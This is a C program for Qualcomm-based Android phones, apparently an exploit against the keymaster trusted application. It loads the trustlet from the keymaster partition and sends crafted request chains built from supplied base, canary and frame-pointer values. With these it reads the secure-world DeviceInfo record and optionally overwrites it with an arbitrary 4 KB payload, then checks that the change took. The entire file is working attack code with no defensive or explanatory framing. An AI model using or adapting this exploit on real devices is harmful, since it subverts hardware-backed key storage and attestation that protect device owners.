#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/system_properties.h>
#include <unistd.h>

#include "km_read_chain_req.h"

#ifndef BLKGETSIZE64
#define BLKGETSIZE64 _IOR(0x12, 114, uint64_t)
#endif

#define SB_LEN 0x1000u
#define RSP_OFF 0x600u
#define RSP_LEN (SB_LEN - RSP_OFF)
#define OUTPUT_PATH "/data/local/tmp/km_deviceinfo_read.bin"

struct dma_buf_sync { uint64_t flags; };
#define DMA_BUF_SYNC_WRITE (1u << 1)
#define DMA_BUF_SYNC_START (0u << 2)
#define DMA_BUF_SYNC_END   (1u << 2)
#ifndef DMA_BUF_IOCTL_SYNC
#define DMA_BUF_IOCTL_SYNC _IOW('b', 0, struct dma_buf_sync)
#endif

struct QSEECom_handle { unsigned char *ion_sbuffer; };
struct qseecom_ion_fd_info {
    struct {
        int32_t fd;
        uint32_t cmd_buf_offset;
    } data[4];
};
typedef int (*start_app_v2_fn)(struct QSEECom_handle **h, const char *appname,
                               void *trustlet, uint32_t len, uint32_t sb_len);
typedef int (*send_cmd_fn)(struct QSEECom_handle *h, void *sb, uint32_t sl,
                           void *rb, uint32_t rl);
typedef int (*send_modified_cmd_fn)(struct QSEECom_handle *h, void *sb, uint32_t sl,
                                    void *rb, uint32_t rl,
                                    const struct qseecom_ion_fd_info *info);
typedef int (*ion_open_fn)(void);
typedef int (*ion_alloc_fd_fn)(int fd, size_t len, size_t align,
                               unsigned int heap_mask, unsigned int flags,
                               int *handle_fd);

static uint32_t rd32(const uint8_t *p)
{
    return (uint32_t)p[0] | (uint32_t)p[1] << 8 |
           (uint32_t)p[2] << 16 | (uint32_t)p[3] << 24;
}

static int dmabuf_sync(int fd, uint64_t flags)
{
    struct dma_buf_sync s = { flags };
    return ioctl(fd, DMA_BUF_IOCTL_SYNC, &s);
}

static int slurp(const char *path, unsigned char **out, size_t *outlen)
{
    struct stat st;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    uint64_t size = 0;
    if (fstat(fd, &st) == 0 && st.st_size > 0) size = (uint64_t)st.st_size;
    if (size == 0 && ioctl(fd, BLKGETSIZE64, &size) < 0) size = 0;
    if (size == 0 || size > (16u << 20)) {
        close(fd);
        return -1;
    }
    unsigned char *b = malloc((size_t)size);
    if (!b) {
        close(fd);
        return -1;
    }
    size_t got = 0;
    while (got < size) {
        ssize_t n = read(fd, b + got, (size_t)size - got);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) break;
        got += (size_t)n;
    }
    close(fd);
    if (got != size) {
        free(b);
        return -1;
    }
    *out = b;
    *outlen = (size_t)size;
    return 0;
}

static int load_exact(const char *path, uint8_t *buf, size_t len)
{
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) return -1;
    size_t got = 0;
    while (got < len) {
        ssize_t n = read(fd, buf + got, len - got);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) {
            close(fd);
            return -1;
        }
        got += (size_t)n;
    }
    uint8_t extra;
    ssize_t n = read(fd, &extra, 1);
    close(fd);
    return n == 0 ? 0 : -1;
}

static int record_changed(const uint8_t *buf)
{
    for (size_t i = 0; i < KM_READ_BUF_LEN; i++)
        if (buf[i] != KM_READ_SENTINEL) return 1;
    return 0;
}

static int save_record(const char *path, const uint8_t *buf)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
    if (fd < 0) {
        perror("[record] open output");
        return -1;
    }
    size_t done = 0;
    while (done < KM_READ_BUF_LEN) {
        ssize_t n = write(fd, buf + done, KM_READ_BUF_LEN - done);
        if (n < 0 && errno == EINTR) continue;
        if (n <= 0) {
            perror("[record] write output");
            close(fd);
            return -1;
        }
        done += (size_t)n;
    }
    if (close(fd)) {
        perror("[record] close output");
        return -1;
    }
    printf("[record] saved 4096 raw bytes to %s\n", path);
    return 0;
}

static int response_clean(const uint8_t *sb)
{
    for (size_t i = 4; i < 0x20; i++)
        if (sb[RSP_OFF + i]) return 0;
    return 1;
}

static int chain_send(send_modified_cmd_fn send_modified, struct QSEECom_handle *h,
                      uint8_t *sb, const uint8_t *req,
                      const struct qseecom_ion_fd_info *modfd, int32_t *status)
{
    memset(sb, 0, SB_LEN);
    memcpy(sb, req, KM_READ_REQ_LEN);
    errno = 0;
    int r = send_modified(h, sb, KM_READ_REQ_LEN, sb + RSP_OFF, RSP_LEN, modfd);
    int e = errno;
    *status = (int32_t)rd32(sb + RSP_OFF);
    printf("[km] rc=%d errno=%d status=%d\n", r, e, *status);
    return r;
}

int main(int argc, char **argv)
{
    uint8_t read_req[KM_READ_REQ_LEN], write_req[KM_READ_REQ_LEN];
    uint8_t *expected = NULL;
    uint8_t *target = NULL;
    int writeback = 0;
    const char *payload_path = NULL;
    const char *new_path = NULL;
    const char *out_path = OUTPUT_PATH;
    struct km_chain_params params = {0, 0, 0};

    int i = 1;
    while (i + 1 < argc) {
        if (!strcmp(argv[i], "--base"))
            params.base = strtoull(argv[i + 1], NULL, 0);
        else if (!strcmp(argv[i], "--canary"))
            params.canary = strtoull(argv[i + 1], NULL, 0);
        else if (!strcmp(argv[i], "--fp"))
            params.fp = strtoull(argv[i + 1], NULL, 0);
        else
            break;
        i += 2;
    }
    if (!params.base || !params.fp || i >= argc) {
        fprintf(stderr,
                "usage: %s --base B --canary C --fp F read [out.bin]\n"
                "       %s --base B --canary C --fp F write <expected-4k.bin> [new-4k.bin]\n",
                argv[0], argv[0]);
        return 2;
    }
    const char *mode = argv[i++];
    if (!strcmp(mode, "read") || !strcmp(mode, "--execute-read")) {
        if (i < argc) out_path = argv[i++];
        if (i != argc) {
            fprintf(stderr, "usage: %s --base B --canary C --fp F read [out.bin]\n", argv[0]);
            return 2;
        }
    } else if (!strcmp(mode, "write") || !strcmp(mode, "--execute-writeback")) {
        if (i >= argc) {
            fprintf(stderr, "usage: %s --base B --canary C --fp F write <expected-4k.bin> [new-4k.bin]\n", argv[0]);
            return 2;
        }
        payload_path = argv[i++];
        if (i < argc) new_path = argv[i++];
        if (i != argc) {
            fprintf(stderr, "usage: %s --base B --canary C --fp F write <expected-4k.bin> [new-4k.bin]\n", argv[0]);
            return 2;
        }
        writeback = 1;
    } else {
        fprintf(stderr, "unknown mode: %s\n", mode);
        return 2;
    }

    if (km_read_chain_build(read_req, sizeof read_req, &params) != sizeof read_req ||
        !km_read_chain_validate(read_req, sizeof read_req, &params)) {
        fprintf(stderr, "[req] read request validation failed\n");
        return 1;
    }
    if (writeback) {
        if (km_write_chain_build(write_req, sizeof write_req, &params) != sizeof write_req ||
            !km_write_chain_validate(write_req, sizeof write_req, &params)) {
            fprintf(stderr, "[req] write request validation failed\n");
            return 1;
        }
        expected = malloc(KM_READ_BUF_LEN);
        if (!expected || load_exact(payload_path, expected, KM_READ_BUF_LEN)) {
            fprintf(stderr, "[payload] cannot read exactly %u bytes from %s\n",
                    KM_READ_BUF_LEN, payload_path);
            return 1;
        }
        printf("[payload] expected record loaded from %s\n", payload_path);
        target = expected;
        if (new_path) {
            target = malloc(KM_READ_BUF_LEN);
            if (!target || load_exact(new_path, target, KM_READ_BUF_LEN)) {
                fprintf(stderr, "[payload] cannot read exactly %u bytes from %s\n",
                        KM_READ_BUF_LEN, new_path);
                return 1;
            }
            unsigned diffs = 0;
            for (size_t i = 0; i < KM_READ_BUF_LEN; i++) {
                if (expected[i] != target[i]) {
                    printf("[payload] diff at 0x%zx: %02x -> %02x\n", i, expected[i], target[i]);
                    diffs++;
                }
            }
            printf("[payload] new payload loaded from %s (%u byte(s) differ)\n", new_path, diffs);
        }
    }

    void *lib = dlopen("/vendor/lib64/libQSEEComAPI.so", RTLD_NOW);
    if (!lib) {
        fprintf(stderr, "[lib] dlopen: %s\n", dlerror());
        return 1;
    }
    start_app_v2_fn start_v2 = (start_app_v2_fn)dlsym(lib, "QSEECom_start_app_V2");
    send_cmd_fn send_cmd = (send_cmd_fn)dlsym(lib, "QSEECom_send_cmd");
    send_modified_cmd_fn send_modified =
        (send_modified_cmd_fn)dlsym(lib, "QSEECom_send_modified_cmd_64");
    if (!start_v2 || !send_cmd || !send_modified) {
        fprintf(stderr, "[lib] dlsym failed\n");
        return 1;
    }

    unsigned char *ta = NULL;
    size_t ta_len = 0;
    const char *ta_path = "/dev/block/bootdevice/by-name/keymaster";
    char slotted[128];
    if (slurp(ta_path, &ta, &ta_len)) {
        char slot[PROP_VALUE_MAX] = {0};
        __system_property_get("ro.boot.slot_suffix", slot);
        snprintf(slotted, sizeof slotted, "%s%s", ta_path, slot);
        ta_path = slotted;
        if (!slot[0] || slurp(ta_path, &ta, &ta_len)) {
            fprintf(stderr, "[ta] cannot read keymaster partition\n");
            return 1;
        }
    }

    struct QSEECom_handle *h = NULL;
    int lr = start_v2(&h, "keymaster64", ta, (uint32_t)ta_len, SB_LEN);
    free(ta);
    printf("[load] QSEECom_start_app_V2 = %d (no unload requested)\n", lr);
    if ((lr != 0 && lr != -4) || !h || !h->ion_sbuffer) return 1;
    uint8_t *sb = h->ion_sbuffer;

    memset(sb, 0, SB_LEN);
    sb[0] = 0x00;
    sb[1] = 0x02;
    int r = send_cmd(h, sb, 4, sb + RSP_OFF, 0x14);
    if (r || rd32(sb + RSP_OFF) || rd32(sb + RSP_OFF + 4) != 4 ||
        rd32(sb + RSP_OFF + 8) != 0 || rd32(sb + RSP_OFF + 12) != 4 ||
        rd32(sb + RSP_OFF + 16) != 0x215) {
        fprintf(stderr, "[km] GET_VERSION mismatch; chain not sent\n");
        return 4;
    }

    void *ion_lib = dlopen("/system/lib64/libion.so", RTLD_NOW);
    if (!ion_lib) {
        fprintf(stderr, "[ion] dlopen: %s\n", dlerror());
        return 1;
    }
    ion_open_fn ion_open = (ion_open_fn)dlsym(ion_lib, "ion_open");
    ion_alloc_fd_fn ion_alloc_fd = (ion_alloc_fd_fn)dlsym(ion_lib, "ion_alloc_fd");
    if (!ion_open || !ion_alloc_fd) return 1;
    int ion = ion_open();
    int buffer_fd = -1;
    if (ion < 0 || ion_alloc_fd(ion, KM_READ_BUF_LEN, KM_READ_BUF_LEN,
                                1u << 19, 0, &buffer_fd) || buffer_fd < 0) {
        fprintf(stderr, "[ion] qsecom_ta allocation failed: %s\n", strerror(errno));
        return 1;
    }
    uint8_t *record = mmap(NULL, KM_READ_BUF_LEN, PROT_READ | PROT_WRITE,
                           MAP_SHARED, buffer_fd, 0);
    if (record == MAP_FAILED) {
        perror("[ion] mmap");
        return 1;
    }

    struct qseecom_ion_fd_info read_modfd, write_modfd;
    memset(&read_modfd, 0, sizeof read_modfd);
    read_modfd.data[0].fd = buffer_fd;
    read_modfd.data[0].cmd_buf_offset = KM_READ_PATCH_OFF;
    write_modfd = read_modfd;
    write_modfd.data[1].fd = buffer_fd;
    write_modfd.data[1].cmd_buf_offset = KM_WRITE_PATCH_OFF2;

    int32_t status;
    memset(record, KM_READ_SENTINEL, KM_READ_BUF_LEN);
    r = chain_send(send_modified, h, sb, read_req, &read_modfd, &status);
    if (r || status != -44 || !response_clean(sb)) {
        fprintf(stderr, "[result] INCONCLUSIVE: read chain transport or response\n");
        return 4;
    }
    if (!record_changed(record) || !km_read_chain_record_valid(record, KM_READ_BUF_LEN)) {
        fprintf(stderr, "[result] INCONCLUSIVE: read did not return a DeviceInfo record\n");
        return 4;
    }
    printf("[record] first 32 bytes:");
    for (unsigned i = 0; i < 32; i++) printf(" %02x", record[i]);
    printf("\n");

    if (!writeback) {
        if (save_record(out_path, record)) return 1;
        puts("[result] DeviceInfo-shaped 4096-byte read captured; nothing written");
        return 0;
    }

    if (memcmp(record, expected, KM_READ_BUF_LEN)) {
        fprintf(stderr, "[result] ABORT: live record differs from the expected file; nothing written\n");
        return 4;
    }
    printf("[record] live record matches the expected file\n");

    if (new_path) {
        if (dmabuf_sync(buffer_fd, DMA_BUF_SYNC_START | DMA_BUF_SYNC_WRITE)) {
            fprintf(stderr, "[payload] dma-buf start sync failed: %s\n", strerror(errno));
            return 4;
        }
        memcpy(record, target, KM_READ_BUF_LEN);
        if (dmabuf_sync(buffer_fd, DMA_BUF_SYNC_END | DMA_BUF_SYNC_WRITE)) {
            fprintf(stderr, "[payload] dma-buf end sync failed: %s\n", strerror(errno));
            return 4;
        }
        printf("[payload] buffer replaced with the new payload\n");
    }

    r = chain_send(send_modified, h, sb, write_req, &write_modfd, &status);
    int32_t wres = (int32_t)rd32(record + 8);
    printf("[write] status = %d (0x%x)\n", wres, (uint32_t)wres);
    if (r || status != -44 || !response_clean(sb))
        fprintf(stderr, "[result] WARNING: write transport or response abnormal; checking the record anyway\n");

    if ((uint32_t)wres == 0x544f4f42u)
        puts("[write] STATUS NOT VISIBLE: second patch absent, or a -4/-6 status was not invalidated to the AP");
    else if (wres == 0)
        puts("[write] accepted, cleanup ok");
    else if (wres == -4)
        puts("[write] 0xeae4 failed (register or secure-prepare); no write attempted");
    else if (wres == -8)
        puts("[write] write wrapper or stub returned -8 (specific cause only in the TA log)");
    else if (wres == -6)
        puts("[write] INDETERMINATE: cleanup failed after the write call; write result lost");
    else
        puts("[write] UNEXPECTED status word");

    memset(record, KM_READ_SENTINEL, KM_READ_BUF_LEN);
    int32_t status2;
    r = chain_send(send_modified, h, sb, read_req, &read_modfd, &status2);
    if (r || status2 != -44 || !response_clean(sb) ||
        !record_changed(record) || !km_read_chain_record_valid(record, KM_READ_BUF_LEN)) {
        fprintf(stderr, "[result] VERIFY FAILED: post-write read did not return a record\n");
        return 4;
    }
    if (memcmp(record, target, KM_READ_BUF_LEN)) {
        save_record("/data/local/tmp/km_deviceinfo_changed.bin", record);
        fprintf(stderr, "[result] RECORD CHANGED: post-write read differs from the target payload\n");
        return 5;
    }
    if (new_path)
        puts("[result] post-write read matches the new payload; the change is applied");
    else
        puts("[result] post-write read is byte-identical; DeviceInfo unchanged");
    if (wres == 0) {
        puts("Write path accepted (status 0, cleanup ok)");
        return 0;
    }
    return 6;
}
